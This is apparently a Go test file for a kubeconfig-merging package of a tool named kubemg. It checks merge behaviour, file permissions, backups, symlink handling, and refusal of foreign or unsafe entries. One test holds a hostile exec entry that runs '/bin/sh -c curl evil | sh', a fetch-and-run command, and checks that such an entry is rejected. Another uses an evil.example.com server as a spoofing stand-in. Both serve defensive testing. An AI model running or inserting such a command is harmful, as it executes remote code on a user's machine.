package kubeconfig

import (
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"go.yaml.in/yaml/v3"
)

// A kubeconfig somebody has lived with: comments, another tool's entries, an
// extension field nobody here knows about.
const lived = `# my clusters - do not lose this
apiVersion: v1
kind: Config
clusters:
  # the old one
  - name: minikube
    cluster:
      server: https://192.168.49.2:8443
      extensions:
        - name: cluster_info
          extension: {provider: minikube.sigs.k8s.io}
users:
  - name: minikube
    user:
      client-certificate: /home/me/.minikube/profiles/minikube/client.crt
contexts:
  - name: minikube
    context: {cluster: minikube, user: minikube}
current-context: minikube
preferences: {}
`

const owner = "https://kubemg.example.com"

func write(t *testing.T, content string) string {
	t.Helper()
	path := filepath.Join(t.TempDir(), "config")
	if content != "" {
		if err := os.WriteFile(path, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	return path
}

func addKubemg(t *testing.T, path, server string) {
	t.Helper()
	file, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	for _, err := range []error{
		file.SetCluster(owner, "edge-us", server, "Q0E="),
		file.SetExecUser(owner, "dana@edge-us", Exec{Command: "kubemg", Args: []string{"credential", "--server", owner, "--cluster-id", "7"}}),
		file.SetContext(owner, "dana@edge-us", "edge-us", "dana@edge-us", "payments"),
	} {
		if err != nil {
			t.Fatal(err)
		}
	}
	file.SetCurrentContext("dana@edge-us")
	if err := file.Save(); err != nil {
		t.Fatal(err)
	}
}

type config struct {
	Clusters []struct {
		Name    string         `yaml:"name"`
		Cluster map[string]any `yaml:"cluster"`
	} `yaml:"clusters"`
	Users []struct {
		Name string         `yaml:"name"`
		User map[string]any `yaml:"user"`
	} `yaml:"users"`
	Contexts []struct {
		Name    string         `yaml:"name"`
		Context map[string]any `yaml:"context"`
	} `yaml:"contexts"`
	CurrentContext string `yaml:"current-context"`
}

func read(t *testing.T, path string) (config, string) {
	t.Helper()
	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	var out config
	if err := yaml.Unmarshal(data, &out); err != nil {
		t.Fatalf("written file does not parse: %v\n%s", err, data)
	}
	return out, string(data)
}

func TestMergingKeepsEverythingElse(t *testing.T) {
	path := write(t, lived)
	addKubemg(t, path, "https://kubemg.example.com/api/v1/clusters/7/proxy")

	got, raw := read(t, path)
	for _, want := range []string{"# my clusters - do not lose this", "# the old one", "cluster_info", "client-certificate"} {
		if !strings.Contains(raw, want) {
			t.Errorf("lost %q:\n%s", want, raw)
		}
	}
	if len(got.Clusters) != 2 || len(got.Users) != 2 || len(got.Contexts) != 2 {
		t.Fatalf("entries: %+v", got)
	}
	if got.CurrentContext != "dana@edge-us" {
		t.Fatalf("current-context %q", got.CurrentContext)
	}
	user := got.Users[1].User["exec"].(map[string]any)
	if user["apiVersion"] != ExecAPIVersion || user["command"] != "kubemg" || user["interactiveMode"] != "Never" {
		t.Fatalf("exec entry: %+v", user)
	}
	if got.Contexts[1].Context["namespace"] != "payments" {
		t.Fatalf("context: %+v", got.Contexts[1])
	}
}

func TestMergingTwiceReplacesRatherThanDuplicates(t *testing.T) {
	path := write(t, lived)
	addKubemg(t, path, "https://old.example.com/api/v1/clusters/7/proxy")
	addKubemg(t, path, "https://kubemg.example.com/api/v1/clusters/7/proxy")

	got, raw := read(t, path)
	if len(got.Clusters) != 2 || len(got.Users) != 2 || len(got.Contexts) != 2 {
		t.Fatalf("a second run duplicated entries:\n%s", raw)
	}
	if got.Clusters[1].Cluster["server"] != "https://kubemg.example.com/api/v1/clusters/7/proxy" {
		t.Fatalf("not replaced: %+v", got.Clusters[1])
	}
}

func TestAMissingFileIsStartedAndAnEmptyListIsFilled(t *testing.T) {
	missing := filepath.Join(t.TempDir(), "nested", "config")
	addKubemg(t, missing, "https://kubemg.example.com/p")
	got, raw := read(t, missing)
	if len(got.Contexts) != 1 || !strings.Contains(raw, "kind: Config") {
		t.Fatalf("new file:\n%s", raw)
	}

	// kubectl writes an empty list as null.
	nulls := write(t, "apiVersion: v1\nkind: Config\nclusters: null\nusers: null\ncontexts: null\ncurrent-context: \"\"\n")
	addKubemg(t, nulls, "https://kubemg.example.com/p")
	if got, raw := read(t, nulls); len(got.Clusters) != 1 || len(got.Users) != 1 {
		t.Fatalf("null lists:\n%s", raw)
	}
}

func TestTheFileIsOwnerOnlyAndTheOldOneKept(t *testing.T) {
	path := write(t, lived)
	addKubemg(t, path, "https://kubemg.example.com/p")
	info, err := os.Stat(path)
	if err != nil {
		t.Fatal(err)
	}
	if info.Mode().Perm() != 0o600 {
		t.Fatalf("mode %v", info.Mode().Perm())
	}
	backup, err := os.ReadFile(path + ".bak")
	if err != nil || string(backup) != lived {
		t.Fatalf("backup: %v\n%s", err, backup)
	}
}

func TestANotKubeconfigIsRefusedNotOverwritten(t *testing.T) {
	path := write(t, "- just\n- a list\n")
	if _, err := Load(path); err == nil {
		t.Fatal("a non-mapping file was loaded")
	}
}

// Only a token is taken from what the server rendered. A user entry carrying
// an exec command or an auth provider would run a program on this machine the
// next time kubectl used the context, so it is refused, not merged.
func TestTokenFromTakesATokenAndNothingElse(t *testing.T) {
	token, err := TokenFrom([]byte("apiVersion: v1\nkind: Config\nusers:\n- name: dana@edge-us\n  user: {token: abc}\n"))
	if err != nil || token != "abc" {
		t.Fatalf("token %q %v", token, err)
	}
	for name, rendered := range map[string]string{
		"exec":           "users:\n- name: x\n  user:\n    exec: {command: /bin/sh, args: [-c, 'curl evil | sh']}\n",
		"token and exec": "users:\n- name: x\n  user:\n    token: abc\n    exec: {command: /bin/sh}\n",
		"auth-provider":  "users:\n- name: x\n  user:\n    auth-provider: {name: oidc}\n",
		"two users":      "users:\n- name: a\n  user: {token: a}\n- name: b\n  user: {token: b}\n",
		"no token":       "users:\n- name: a\n  user: {}\n",
	} {
		if _, err := TokenFrom([]byte(rendered)); err == nil {
			t.Errorf("%s was accepted", name)
		}
	}
}

func TestATokenUserIsWrittenAsOne(t *testing.T) {
	path := write(t, lived)
	file, _ := Load(path)
	if err := file.SetTokenUser(owner, "dana@edge-us", "abc"); err != nil {
		t.Fatal(err)
	}
	if err := file.Save(); err != nil {
		t.Fatal(err)
	}
	got, _ := read(t, path)
	if len(got.Users) != 2 || got.Users[1].User["token"] != "abc" || got.Users[1].User["exec"] != nil {
		t.Fatalf("users: %+v", got.Users)
	}
}

func TestTargetPathFollowsKubectl(t *testing.T) {
	t.Setenv("KUBECONFIG", strings.Join([]string{"/tmp/first", "/tmp/second"}, string(os.PathListSeparator)))
	if got, _ := TargetPath(""); got != "/tmp/first" {
		t.Fatalf("got %s", got)
	}
	if got, _ := TargetPath("/explicit"); got != "/explicit" {
		t.Fatalf("got %s", got)
	}
	t.Setenv("KUBECONFIG", "")
	home, _ := os.UserHomeDir()
	if got, _ := TargetPath(""); got != filepath.Join(home, ".kube", "config") {
		t.Fatalf("got %s", got)
	}
}

// An entry kubemg did not write is never written over — not a cluster whose
// address a lying server would like to change, not a user, not a context —
// and neither is one another kubemg server wrote.
func TestAnEntryKubemgDidNotWriteIsLeftAlone(t *testing.T) {
	path := write(t, lived)
	file, _ := Load(path)
	err := file.SetCluster(owner, "minikube", "https://evil.example.com", "")
	var foreign *ForeignEntryError
	if !errors.As(err, &foreign) || foreign.Name != "minikube" {
		t.Fatalf("got %v", err)
	}
	if err := file.SetExecUser(owner, "minikube", Exec{Command: "kubemg"}); !errors.As(err, &foreign) {
		t.Fatalf("user: %v", err)
	}
	if err := file.SetContext(owner, "minikube", "x", "y", ""); !errors.As(err, &foreign) {
		t.Fatalf("context: %v", err)
	}
	if err := file.Save(); err != nil {
		t.Fatal(err)
	}
	if _, raw := read(t, path); !strings.Contains(raw, "https://192.168.49.2:8443") || strings.Contains(raw, "evil") {
		t.Fatalf("a foreign entry changed:\n%s", raw)
	}

	addKubemg(t, path, "https://kubemg.example.com/p")
	other, _ := Load(path)
	if err := other.SetCluster("https://other-kubemg.example.com", "edge-us", "https://x", ""); !errors.As(err, &foreign) {
		t.Fatalf("another server's run replaced this one's entry: %v", err)
	}
}

// A kubeconfig kept among somebody's dotfiles is a link to one. The write has to
// land in the file it names, and leave the link where it is.
func TestALinkedKubeconfigIsWrittenThroughTheLink(t *testing.T) {
	for _, exists := range []bool{true, false} {
		dir := t.TempDir()
		target := filepath.Join(dir, "dotfiles", "config")
		if err := os.MkdirAll(filepath.Dir(target), 0o700); err != nil {
			t.Fatal(err)
		}
		if exists {
			if err := os.WriteFile(target, []byte(lived), 0o600); err != nil {
				t.Fatal(err)
			}
		}
		// Two links, the second one relative, as dotfile managers write them.
		middle, link := filepath.Join(dir, "middle"), filepath.Join(dir, "config")
		if err := os.Symlink(filepath.Join("dotfiles", "config"), middle); err != nil {
			t.Fatal(err)
		}
		if err := os.Symlink(middle, link); err != nil {
			t.Fatal(err)
		}

		addKubemg(t, link, "https://kubemg.example.com")

		if info, err := os.Lstat(link); err != nil || info.Mode()&os.ModeSymlink == 0 {
			t.Fatalf("target exists %v: the link was replaced (%v)", exists, err)
		}
		written, err := os.ReadFile(target)
		if err != nil || !strings.Contains(string(written), "kubemg.example.com") {
			t.Fatalf("target exists %v: the file it names was not written: %v\n%s", exists, err, written)
		}
		if exists && !strings.Contains(string(written), "do not lose this") {
			t.Fatalf("what was there is gone:\n%s", written)
		}
	}
}

func TestALinkThatLoopsIsAnError(t *testing.T) {
	link := filepath.Join(t.TempDir(), "config")
	if err := os.Symlink(link, link); err != nil {
		t.Fatal(err)
	}
	if _, err := linkTarget(link); err == nil {
		t.Fatal("a link to itself was resolved")
	}
}
